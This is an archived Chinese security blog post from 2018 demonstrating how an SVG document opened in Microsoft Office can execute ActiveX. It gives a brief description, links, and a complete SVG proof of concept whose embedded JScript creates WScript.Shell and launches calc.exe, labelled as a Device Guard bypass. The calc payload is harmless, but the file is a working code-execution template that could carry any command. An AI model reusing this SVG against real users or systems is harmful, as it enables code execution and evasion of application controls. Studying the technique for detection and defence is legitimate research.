---
title: SVG_ActiveX
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/SVG-ActiveX.html
published_at: '2018-09-09'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- windows
- ATT&CK
summary: 1实际上我们不需要Internet Explorer来执行ActiveX 2我们将使用Microsoft Office与Microsoft Office一起使用浏览器Microsoft Office通过SVG Document执行ActiveX
  [3]注意此方法仅适用于Web浏览器Microsoft Office中的S...
license: 版权归原作者所有
content_hash: sha256:df235a6259496d553a1ab6f42127c94856c2d52bb0ed60f9ff95a48e5ff29b8d
---

> **原文标题**：SVG_ActiveX
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/SVG-ActiveX.html>
> **发布日期**：2018-09-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/IMG_20180909_194222.jpg)

## 视频演示：

[1](https://demonsec666.oss-cn-qingdao.aliyuncs.com/IMG_20180909_194222.jpg)实际上我们不需要Internet Explorer来执行ActiveX

[2](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1536493682651.jpg)我们将使用Microsoft Office与Microsoft Office一起使用浏览器Microsoft Office通过SVG Document执行ActiveX

[3]注意此方法仅适用于Web浏览器Microsoft Office中的SVG Document

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1536493682651.jpg)

<https://homjxi0e.wordpress.com/2018/08/26/svg-document-activex-alongside-microsoft-word-execution/>

<https://gist.githubusercontent.com/homjxi0e/4a38b2402e77a536a4deb17928f9a8b0/raw/332b3fa640bb2fff6c59b38a28eaea39b9ec5df6/x000x02.svg>

```stylus
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg"
xmlns:xlink="http://www.w3.org/1999/xlink" width="600" height="600">

	<script language="JScript">

		<![CDATA[				<!-- Author Matt harr0ey @harr0ey		<!-- Topic: Device Guard Bypassing		<!-- WScript inside SVG			var r = new ActiveXObject("WScript.Shell").Run("calc.exe");    ]]>
  </script>
  <rect id="square" width="0" height="0" fill="#ff0000"
   x="10" y="10" />
</svg>
```
